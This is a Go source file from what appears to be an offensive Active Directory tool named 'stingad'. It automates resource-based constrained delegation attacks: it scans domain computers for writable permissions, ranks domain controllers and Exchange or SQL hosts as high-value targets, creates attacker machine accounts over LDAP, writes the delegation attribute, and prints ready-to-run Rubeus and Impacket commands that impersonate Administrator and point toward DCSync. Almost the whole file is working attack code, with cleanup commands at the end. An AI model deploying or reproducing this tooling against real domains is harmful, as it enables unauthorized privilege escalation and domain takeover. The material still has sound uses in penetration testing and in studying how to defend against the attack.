package ldap

import (
	"fmt"
	"strings"
	"time"
	"unicode/utf16"

	"github.com/go-ldap/ldap/v3"
	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
)

// RBCDTarget represents a computer that can be exploited via RBCD
type RBCDTarget struct {
	Name             string
	DN               string
	OperatingSystem  string
	IsDC             bool
	IsHighValue      bool
	Permissions      []string
	RequiredQuota    int
	CurrentUserQuota int
	CanExploit       bool
	Reason           string
}

// FindRBCDTargets finds all computers where current user can configure RBCD
func FindRBCDTargets() error {
	output.PrintHeader("Find RBCD Targets")
	output.PrintInfo("Analyzing exploitable computers for RBCD attacks...")
	output.Print("")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("not connected to domain")
	}

	// Ensure LDAP connection
	if ctx.Conn == nil {
		if err := ctx.Connect(); err != nil {
			return fmt.Errorf("failed to connect to LDAP: %w", err)
		}
	}

	// Get current user's SID and group memberships
	output.PrintInfo("Identifying your permissions...")
	currentUserSID, groupSIDs, err := getCurrentUserSIDsForRBCD(ctx)
	if err != nil {
		return fmt.Errorf("failed to get current user SIDs: %w", err)
	}

	allSIDs := append([]string{currentUserSID}, groupSIDs...)
	output.PrintVerbose("Checking permissions for %d principal(s)", len(allSIDs))

	// Check machine account quota
	quota, used, err := getUserMachineQuota(ctx, currentUserSID)
	if err != nil {
		output.PrintWarning("Could not determine machine account quota: %v", err)
		quota = 0
	}

	remaining := quota - used
	if remaining > 0 {
		output.PrintSuccess("Machine account quota: %d used, %d remaining", used, remaining)
	} else if quota == 0 {
		output.PrintWarning("Machine account quota: 0 (cannot add machines)")
	} else {
		output.PrintWarning("Machine account quota: %d used, %d available (EXHAUSTED)", used, quota)
	}

	output.Print("")
	output.PrintInfo("Scanning domain computers for exploitable permissions...")

	// Find all computers in domain
	filter := "(objectCategory=computer)"
	attributes := []string{
		"sAMAccountName",
		"distinguishedName",
		"operatingSystem",
		"userAccountControl",
		"nTSecurityDescriptor",
	}

	result, err := ctx.Search(filter, attributes, ctx.BaseDN)
	if err != nil {
		return fmt.Errorf("failed to query computers: %w", err)
	}

	output.PrintVerbose("Found %d computer(s), analyzing permissions...", len(result.Entries))

	var targets []*RBCDTarget
	highValueCount := 0
	exploitableCount := 0

	for _, entry := range result.Entries {
		target := analyzeComputerForRBCD(entry, allSIDs, remaining, ctx)
		if target != nil && len(target.Permissions) > 0 {
			targets = append(targets, target)
			if target.IsHighValue {
				highValueCount++
			}
			if target.CanExploit {
				exploitableCount++
			}
		}
	}

	output.Print("")

	if len(targets) == 0 {
		output.PrintWarning("No computers found where you can configure RBCD")
		output.PrintInfo("You need one of the following permissions on a computer:")
		output.PrintInfo("  • GenericAll")
		output.PrintInfo("  • WriteDacl")
		output.PrintInfo("  • WriteProperty (msDS-AllowedToActOnBehalfOfOtherIdentity)")
		return nil
	}

	// Display results
	displayRBCDTargets(targets, remaining)

	output.Print("")
	output.PrintSuccess("Summary: Found %d exploitable computer(s)", len(targets))
	if highValueCount > 0 {
		output.PrintError("  → %d HIGH VALUE TARGET(S) (DCs, Exchange, SQL)", highValueCount)
	}
	if exploitableCount > 0 {
		output.PrintSuccess("  → %d immediately exploitable (have quota)", exploitableCount)
	}
	if len(targets)-exploitableCount > 0 {
		output.PrintWarning("  → %d require quota (cannot add machines)", len(targets)-exploitableCount)
	}

	return nil
}

// analyzeComputerForRBCD checks if a computer is exploitable via RBCD
func analyzeComputerForRBCD(entry interface{}, userSIDs []string, quota int, ctx *auth.Context) *RBCDTarget {
	e, ok := entry.(interface {
		GetAttributeValue(string) string
		GetAttributeValues(string) []string
		GetRawAttributeValue(string) []byte
		DN() string
	})
	if !ok {
		return nil
	}

	name := e.GetAttributeValue("sAMAccountName")
	dn := e.DN()
	os := e.GetAttributeValue("operatingSystem")

	// Parse nTSecurityDescriptor
	sdBytes := e.GetRawAttributeValue("nTSecurityDescriptor")
	if len(sdBytes) == 0 {
		return nil
	}

	sd, err := ParseSecurityDescriptor(sdBytes)
	if err != nil {
		return nil
	}

	// Check for relevant permissions
	var permissions []string
	hasPermission := false

	for _, ace := range sd.DACL {
		// Check if ACE applies to current user
		if !contains(userSIDs, ace.SID) {
			continue
		}

		// Check for exploitable permissions
		const (
			GENERIC_ALL    = 0x10000000
			WRITE_DACL     = 0x00040000
			WRITE_PROPERTY = 0x00000020
		)

		if ace.AccessMask&GENERIC_ALL != 0 {
			permissions = append(permissions, "GenericAll")
			hasPermission = true
		}
		if ace.AccessMask&WRITE_DACL != 0 {
			permissions = append(permissions, "WriteDacl")
			hasPermission = true
		}
		if ace.AccessMask&WRITE_PROPERTY != 0 {
			permissions = append(permissions, "WriteProperty")
			hasPermission = true
		}
	}

	if !hasPermission {
		return nil
	}

	// Determine if high value target
	isDC := false
	isHighValue := false

	uacStr := e.GetAttributeValue("userAccountControl")
	if uacStr != "" {
		var uac int
		fmt.Sscanf(uacStr, "%d", &uac)
		// SERVER_TRUST_ACCOUNT = 0x2000 (8192)
		if uac&0x2000 != 0 {
			isDC = true
			isHighValue = true
		}
	}

	// Check for high-value keywords in hostname or OS
	highValueKeywords := []string{"exchange", "sql", "backup", "admin"}
	nameLower := strings.ToLower(name)
	osLower := strings.ToLower(os)

	for _, keyword := range highValueKeywords {
		if strings.Contains(nameLower, keyword) || strings.Contains(osLower, keyword) {
			isHighValue = true
			break
		}
	}

	// Determine if exploitable (have quota)
	canExploit := quota > 0
	reason := ""
	requiredQuota := 1

	if !canExploit {
		reason = "No machine account quota available"
	}

	target := &RBCDTarget{
		Name:             name,
		DN:               dn,
		OperatingSystem:  os,
		IsDC:             isDC,
		IsHighValue:      isHighValue,
		Permissions:      permissions,
		RequiredQuota:    requiredQuota,
		CurrentUserQuota: quota,
		CanExploit:       canExploit,
		Reason:           reason,
	}

	return target
}

// displayRBCDTargets displays the found RBCD targets
func displayRBCDTargets(targets []*RBCDTarget, quota int) {
	// Separate into categories
	var highValue []*RBCDTarget
	var exploitable []*RBCDTarget
	var needsQuota []*RBCDTarget

	for _, target := range targets {
		if target.IsHighValue {
			highValue = append(highValue, target)
		}
		if target.CanExploit {
			exploitable = append(exploitable, target)
		} else {
			needsQuota = append(needsQuota, target)
		}
	}

	// Display high value targets first
	if len(highValue) > 0 {
		output.PrintError("═══════════════════════════════════════════════════════════")
		output.PrintError("HIGH VALUE TARGETS (%d)", len(highValue))
		output.PrintError("═══════════════════════════════════════════════════════════")
		output.Print("")

		for i, target := range highValue {
			icon := "[!]"
			if target.IsDC {
				icon = "[!!!]"
			}

			output.PrintError("%s %s", icon, target.Name)
			if target.IsDC {
				output.PrintError("    Type: DOMAIN CONTROLLER")
			} else {
				output.PrintInfo("    OS: %s", target.OperatingSystem)
			}
			output.PrintInfo("    Permissions: %s", strings.Join(target.Permissions, ", "))

			if target.CanExploit {
				output.PrintSuccess("    Status: EXPLOITABLE NOW")
				output.PrintInfo("    Command: stingad auto-rbcd --target %s", target.Name)
			} else {
				output.PrintWarning("    Status: Need machine account quota")
			}

			if i < len(highValue)-1 {
				output.Print("")
			}
		}
		output.Print("")
	}

	// Display exploitable targets
	if len(exploitable) > 0 && len(highValue) != len(exploitable) {
		output.PrintWarning("═══════════════════════════════════════════════════════════")
		output.PrintWarning("EXPLOITABLE TARGETS (%d)", len(exploitable))
		output.PrintWarning("═══════════════════════════════════════════════════════════")
		output.Print("")

		displayCount := 0
		for _, target := range exploitable {
			if target.IsHighValue {
				continue // Already displayed
			}

			output.PrintWarning("[+] %s", target.Name)
			output.PrintVerbose("    OS: %s", target.OperatingSystem)
			output.PrintInfo("    Permissions: %s", strings.Join(target.Permissions, ", "))
			output.PrintInfo("    Command: stingad auto-rbcd --target %s", target.Name)

			displayCount++
			if displayCount >= 10 && !output.IsVerboseMode() {
				output.Print("")
				output.PrintInfo("... and %d more (use -v to see all)", len(exploitable)-len(highValue)-displayCount)
				break
			}
			if displayCount < len(exploitable)-len(highValue) {
				output.Print("")
			}
		}
		output.Print("")
	}

	// Display targets that need quota
	if len(needsQuota) > 0 && output.IsVerboseMode() {
		output.PrintInfo("═══════════════════════════════════════════════════════════")
		output.PrintInfo("REQUIRES QUOTA (%d)", len(needsQuota))
		output.PrintInfo("═══════════════════════════════════════════════════════════")
		output.Print("")

		for i, target := range needsQuota {
			output.PrintInfo("[*] %s", target.Name)
			output.PrintVerbose("    OS: %s", target.OperatingSystem)
			output.PrintInfo("    Permissions: %s", strings.Join(target.Permissions, ", "))
			output.PrintWarning("    Blocked: %s", target.Reason)

			if i < len(needsQuota)-1 && i < 5 {
				output.Print("")
			}
			if i == 5 {
				output.Print("")
				output.PrintInfo("... and %d more", len(needsQuota)-6)
				break
			}
		}
		output.Print("")
	}
}

// getCurrentUserSIDsForRBCD gets current user SID and group SIDs
func getCurrentUserSIDsForRBCD(ctx *auth.Context) (string, []string, error) {
	// Get current user
	filter := fmt.Sprintf("(sAMAccountName=%s)", ctx.Username)
	attributes := []string{"objectSid", "memberOf", "primaryGroupID"}

	result, err := ctx.Search(filter, attributes, ctx.BaseDN)
	if err != nil || len(result.Entries) == 0 {
		return "", nil, fmt.Errorf("failed to find current user")
	}

	userSIDBytes := result.Entries[0].GetRawAttributeValue("objectSid")
	userSID, err := parseSID(userSIDBytes)
	if err != nil {
		return "", nil, err
	}

	// Get group SIDs
	var groupSIDs []string

	// Add well-known SIDs
	groupSIDs = append(groupSIDs, "S-1-5-11") // Authenticated Users
	groupSIDs = append(groupSIDs, "S-1-1-0")  // Everyone

	// Get memberOf groups
	memberOf := result.Entries[0].GetAttributeValues("memberOf")
	for _, groupDN := range memberOf {
		groupFilter := fmt.Sprintf("(distinguishedName=%s)", groupDN)
		groupResult, err := ctx.Search(groupFilter, []string{"objectSid"}, ctx.BaseDN)
		if err == nil && len(groupResult.Entries) > 0 {
			groupSIDBytes := groupResult.Entries[0].GetRawAttributeValue("objectSid")
			if groupSID, err := parseSID(groupSIDBytes); err == nil {
				groupSIDs = append(groupSIDs, groupSID)
			}
		}
	}

	return userSID, groupSIDs, nil
}

// getUserMachineQuota checks machine account quota for current user
func getUserMachineQuota(ctx *auth.Context, userSID string) (quota int, used int, err error) {
	// Get domain quota
	filter := "(objectClass=domain)"
	attributes := []string{"ms-DS-MachineAccountQuota"}

	result, err := ctx.Search(filter, attributes, ctx.BaseDN)
	if err != nil || len(result.Entries) == 0 {
		return 0, 0, fmt.Errorf("failed to query domain quota")
	}

	quotaStr := result.Entries[0].GetAttributeValue("ms-DS-MachineAccountQuota")
	if quotaStr != "" {
		fmt.Sscanf(quotaStr, "%d", &quota)
	} else {
		quota = 10 // Default
	}

	// Count machines created by user
	compFilter := "(objectCategory=computer)"
	compAttrs := []string{"ms-DS-CreatorSID"}

	compResult, err := ctx.Search(compFilter, compAttrs, ctx.BaseDN)
	if err != nil {
		return quota, 0, nil
	}

	for _, entry := range compResult.Entries {
		creatorSIDBytes := entry.GetRawAttributeValue("ms-DS-CreatorSID")
		if len(creatorSIDBytes) > 0 {
			creatorSID, err := parseSID(creatorSIDBytes)
			if err == nil && creatorSID == userSID {
				used++
			}
		}
	}

	return quota, used, nil
}

// AutoRBCD automates RBCD attack setup and provides exploitation commands
func AutoRBCD(targetComputer, controlledAccount string, createMachine bool, machinePassword string) error {
	output.PrintHeader("Automatic RBCD Setup")
	output.PrintInfo("Target: %s", targetComputer)

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("not connected to domain")
	}

	// Ensure LDAP connection
	if ctx.Conn == nil {
		if err := ctx.Connect(); err != nil {
			return fmt.Errorf("failed to connect to LDAP: %w", err)
		}
	}

	output.Print("")
	output.PrintInfo("Step 1: Validating permissions on target...")

	// Verify target exists and check permissions
	if err := verifyRBCDPermissions(ctx, targetComputer); err != nil {
		return err
	}

	output.PrintSuccess("✓ You have permission to configure RBCD on %s", targetComputer)

	// Determine controlled account
	var finalControlledAccount string
	var accountPassword string

	if controlledAccount != "" {
		// Use specified account
		finalControlledAccount = controlledAccount
		output.Print("")
		output.PrintInfo("Step 2: Using specified account: %s", controlledAccount)
	} else if createMachine {
		// Create new machine account
		output.Print("")
		output.PrintInfo("Step 2: Creating machine account...")

		// Check quota
		userSID, _, err := getCurrentUserSIDsForRBCD(ctx)
		if err != nil {
			return fmt.Errorf("failed to get user SID: %w", err)
		}

		quota, used, err := getUserMachineQuota(ctx, userSID)
		if err != nil {
			output.PrintWarning("Could not verify quota: %v", err)
		}

		remaining := quota - used
		if remaining <= 0 && quota != 10 {
			return fmt.Errorf("machine account quota exhausted (%d/%d used)", used, quota)
		}

		// Generate machine account name
		machineName := generateMachineName(ctx)
		finalControlledAccount = machineName + "$"

		// Generate or use provided password
		if machinePassword == "" {
			accountPassword = generateRandomPassword(16)
		} else {
			accountPassword = machinePassword
		}

		output.PrintInfo("Creating machine account: %s", machineName)
		output.PrintVerbose("Password: %s", accountPassword)

		// Create machine account
		if err := createMachineAccountForRBCD(ctx, machineName, accountPassword); err != nil {
			return fmt.Errorf("failed to create machine account: %w", err)
		}

		output.PrintSuccess("✓ Machine account created: %s", finalControlledAccount)
	} else {
		return fmt.Errorf("no controlled account specified (use --controlled or --create-machine)")
	}

	// Configure RBCD
	output.Print("")
	output.PrintInfo("Step 3: Configuring RBCD...")

	if err := SetRBCD(targetComputer, finalControlledAccount); err != nil {
		return fmt.Errorf("failed to configure RBCD: %w", err)
	}

	// Generate exploitation commands
	output.Print("")
	output.PrintHeader("RBCD Attack Ready!")
	output.Print("")

	generateExploitationCommands(ctx, targetComputer, finalControlledAccount, accountPassword)

	return nil
}

// verifyRBCDPermissions checks if current user can configure RBCD on target
func verifyRBCDPermissions(ctx *auth.Context, targetComputer string) error {
	targetSearch := strings.TrimSuffix(targetComputer, "$")

	// Find target computer
	filter := fmt.Sprintf("(&(objectClass=computer)(samAccountName=%s$))", targetSearch)
	attributes := []string{
		"distinguishedName",
		"samAccountName",
		"nTSecurityDescriptor",
	}

	result, err := ctx.Search(filter, attributes, ctx.BaseDN)
	if err != nil || len(result.Entries) == 0 {
		return fmt.Errorf("target computer not found: %s", targetComputer)
	}

	entry := result.Entries[0]

	// Get current user SIDs
	userSID, groupSIDs, err := getCurrentUserSIDsForRBCD(ctx)
	if err != nil {
		return fmt.Errorf("failed to get current user SIDs: %w", err)
	}

	allSIDs := append([]string{userSID}, groupSIDs...)

	// Parse security descriptor
	sdBytes := entry.GetRawAttributeValue("nTSecurityDescriptor")
	if len(sdBytes) == 0 {
		return fmt.Errorf("could not read security descriptor")
	}

	sd, err := ParseSecurityDescriptor(sdBytes)
	if err != nil {
		return fmt.Errorf("failed to parse security descriptor: %w", err)
	}

	// Check for required permissions
	const (
		GENERIC_ALL    = 0x10000000
		WRITE_DACL     = 0x00040000
		WRITE_PROPERTY = 0x00000020
	)

	hasPermission := false
	var permissions []string

	for _, ace := range sd.DACL {
		if !contains(allSIDs, ace.SID) {
			continue
		}

		if ace.AccessMask&GENERIC_ALL != 0 {
			hasPermission = true
			permissions = append(permissions, "GenericAll")
		}
		if ace.AccessMask&WRITE_DACL != 0 {
			hasPermission = true
			permissions = append(permissions, "WriteDacl")
		}
		if ace.AccessMask&WRITE_PROPERTY != 0 {
			hasPermission = true
			permissions = append(permissions, "WriteProperty")
		}
	}

	if !hasPermission {
		return fmt.Errorf("insufficient permissions on %s (need GenericAll, WriteDacl, or WriteProperty)", targetComputer)
	}

	output.PrintVerbose("Permissions found: %s", strings.Join(permissions, ", "))
	return nil
}

// createMachineAccountForRBCD creates a machine account for RBCD attack
func createMachineAccountForRBCD(ctx *auth.Context, machineName, password string) error {
	// Build DN
	dn := fmt.Sprintf("CN=%s,CN=Computers,%s", machineName, ctx.BaseDN)

	// Encode password (Unicode with quotes)
	passwordBytes := encodePassword(password)

	// Build SPNs
	fqdn := fmt.Sprintf("%s.%s", machineName, ctx.Domain)
	spns := []string{
		fmt.Sprintf("HOST/%s", fqdn),
		fmt.Sprintf("HOST/%s", machineName),
		fmt.Sprintf("RestrictedKrbHost/%s", fqdn),
		fmt.Sprintf("RestrictedKrbHost/%s", machineName),
	}

	// Create add request
	addReq := ldap.NewAddRequest(dn, nil)
	addReq.Attribute("objectClass", []string{"computer"})
	addReq.Attribute("sAMAccountName", []string{machineName + "$"})
	addReq.Attribute("userAccountControl", []string{"4096"}) // WORKSTATION_TRUST_ACCOUNT
	addReq.Attribute("dNSHostName", []string{fqdn})
	addReq.Attribute("servicePrincipalName", spns)
	addReq.Attribute("unicodePwd", []string{string(passwordBytes)})

	if err := ctx.Conn.Add(addReq); err != nil {
		return fmt.Errorf("LDAP add failed: %w", err)
	}

	return nil
}

// generateMachineName generates a random machine account name
func generateMachineName(ctx *auth.Context) string {
	// Use timestamp-based name
	timestamp := time.Now().Unix()
	return fmt.Sprintf("RBCD-%d", timestamp%100000)
}

// encodePassword encodes password for unicodePwd attribute
func encodePassword(password string) []byte {
	// Password must be enclosed in quotes
	quoted := "\"" + password + "\""

	// Convert to UTF-16LE
	utf16Password := utf16.Encode([]rune(quoted))
	bytes := make([]byte, len(utf16Password)*2)

	for i, r := range utf16Password {
		bytes[i*2] = byte(r)
		bytes[i*2+1] = byte(r >> 8)
	}

	return bytes
}

// generateExploitationCommands generates ready-to-run commands
func generateExploitationCommands(ctx *auth.Context, target, controlled, password string) {
	targetClean := strings.TrimSuffix(target, "$")
	controlledClean := strings.TrimSuffix(controlled, "$")

	targetFqdn := targetClean
	if !strings.Contains(targetFqdn, ".") {
		targetFqdn = fmt.Sprintf("%s.%s", targetClean, ctx.Domain)
	}

	output.PrintSuccess("RBCD Configuration Complete!")
	output.Print("")
	output.PrintInfo("Target: %s", target)
	output.PrintInfo("Controlled Account: %s", controlled)
	if password != "" {
		output.PrintInfo("Password: %s", password)
	}
	output.Print("")

	output.PrintHeader("Next Steps - Choose Your Tool:")
	output.Print("")

	// Rubeus commands
	output.PrintWarning("═══ Option 1: Rubeus (Windows) ═══")
	output.Print("")
	output.PrintInfo("Step 1: Calculate hash from password")
	output.Print("  Rubeus.exe hash /password:%s /user:%s /domain:%s", password, controlled, ctx.Domain)
	output.Print("")
	output.PrintInfo("Step 2: Perform S4U attack (use hash from step 1)")
	output.Print("  Rubeus.exe s4u /user:%s /rc4:<HASH_FROM_STEP1> \\", controlledClean)
	output.Print("    /impersonateuser:Administrator \\")
	output.Print("    /msdsspn:cifs/%s \\", targetFqdn)
	output.Print("    /domain:%s /dc:%s /ptt", ctx.Domain, ctx.DomainController)
	output.Print("")
	output.PrintSuccess("  → Ticket will be injected into memory (use /ptt)")
	output.PrintInfo("  → Access target: dir \\\\%s\\c$", targetClean)
	output.Print("")

	// Impacket commands
	output.PrintWarning("═══ Option 2: Impacket (Linux) ═══")
	output.Print("")
	output.PrintInfo("Step 1: Get TGT for controlled account")
	output.Print("  getTGT.py %s/%s:'%s'", ctx.Domain, controlled, password)
	output.Print("")
	output.PrintInfo("Step 2: Perform S4U2Self + S4U2Proxy")
	output.Print("  getST.py -spn cifs/%s -impersonate Administrator \\", targetFqdn)
	output.Print("    -dc-ip %s %s/%s -k -no-pass", ctx.DomainController, ctx.Domain, controlled)
	output.Print("")
	output.PrintSuccess("  → Ticket saved as Administrator.ccache")
	output.PrintInfo("  → Use with: export KRB5CCNAME=Administrator.ccache")
	output.PrintInfo("  → Access target: smbclient.py -k -no-pass %s/Administrator@%s", ctx.Domain, targetFqdn)
	output.Print("")

	// Alternative services
	output.PrintInfo("═══ Other Services ═══")
	output.Print("")
	output.PrintInfo("LDAP access (DCSync, etc.):")
	output.Print("  Rubeus: /msdsspn:ldap/%s", targetFqdn)
	output.Print("  Impacket: -spn ldap/%s", targetFqdn)
	output.Print("")
	output.PrintInfo("HTTP access (if available):")
	output.Print("  Rubeus: /msdsspn:http/%s", targetFqdn)
	output.Print("  Impacket: -spn http/%s", targetFqdn)
	output.Print("")

	// Cleanup
	output.PrintWarning("═══ Cleanup ═══")
	output.Print("")
	output.PrintInfo("Remove RBCD configuration:")
	output.Print("  stingad rbcd-clear --target %s --force", target)
	output.Print("")
	if password != "" {
		output.PrintInfo("Disable machine account:")
		output.Print("  stingad disable-machine --target %s", controlled)
		output.Print("")
	}
}
